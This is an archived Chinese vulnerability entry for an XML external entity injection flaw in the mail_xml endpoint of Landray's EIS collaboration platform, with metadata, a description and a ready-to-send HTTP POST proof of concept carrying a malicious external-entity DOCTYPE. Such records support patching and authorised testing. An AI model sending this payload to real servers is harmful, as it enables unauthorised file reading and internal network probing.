---
title: 蓝凌EIS智慧协同平台 /mail/mail_server.aspx/mail_xml XML 外部实体注入漏洞
cve: ''
severity: 高危
type: XML外部实体注入
vendor: landray
product: 蓝凌EIS智慧协同平台
published: '2025-12-12'
poc: Public
language: http
source: https://gobysec.net/updates#Landray
biupoc_url: https://poc.biu.life/ti/6tzPKxiFOjW10Bet9sbfELbUZr92xypqFhxVV293FD4jw2bERWVJIlX61fAbLGZAhO5bnswPVXkrHXhiFBtKHyC73owT6sphtlDFo2om2nGQMcjD84u-TYdxeeJgccA9elWgncBt_zgJLByPWg
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0mail_xml%E5%AD%98%E5%9C%A8XXE%E6%B3%A8%E5%85%A5.md
- https://www.ddpoc.com/DVB-2025-10454.html
- https://zhuanlan.zhihu.com/p/1990942848875528611
- https://vip.bdziyi.com/author/1/page/1098/?tab=post&status=forum_post&orderby=comment_count
---

# 蓝凌EIS智慧协同平台 /mail/mail_server.aspx/mail_xml XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6tzPKxiFOjW10Bet9sbfELbUZr92xypqFhxVV293FD4jw2bERWVJIlX61fAbLGZAhO5bnswPVXkrHXhiFBtKHyC73owT6sphtlDFo2om2nGQMcjD84u-TYdxeeJgccA9elWgncBt_zgJLByPWg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML外部实体注入
- **影响产品**：蓝凌EIS智慧协同平台
- **收录日期**：2025-12-12
- **PoC 状态**：Public

## 描述

蓝凌EIS智慧协同平台的 /mail/mail_server.aspx/mail_XML 接口存在XML外部实体注入（XXE）漏洞。该接口在处理XML格式请求时，未对XML内容进行严格的安全校验，允许攻击者注入包含外部实体引用的恶意XML代码。攻击者可构造包含DNSlog地址的恶意XML payload，诱导服务器解析并访问指定DNSlog服务器，通过DNSlog记录验证漏洞存在。该漏洞可能导致服务器本地敏感文件读取、内部网络探测、敏感信息泄露等严重安全风险。

## PoC

```http
POST /mail/mail_server.aspx/mail_xml?type=add HTTP/1.1
Host: 
User-Agent: Mozilla/5.0
Connection: close
Content-Length: 81
Accept: */*
Accept-Encoding: gzip, deflate
Content-Type: application/xml

<!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://127.0.0.1/test.xml"> %remote;]>
```

独立文件：[`pocs/2025/2025_蓝凌eis智慧协同平台-mail-mail-server-aspx-mail-xml-xml-外部实体注入漏洞.http`](../../pocs/2025/2025_蓝凌eis智慧协同平台-mail-mail-server-aspx-mail-xml-xml-外部实体注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Landray
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0mail_xml%E5%AD%98%E5%9C%A8XXE%E6%B3%A8%E5%85%A5.md
- https://www.ddpoc.com/DVB-2025-10454.html
- https://zhuanlan.zhihu.com/p/1990942848875528611
- https://vip.bdziyi.com/author/1/page/1098/?tab=post&status=forum_post&orderby=comment_count
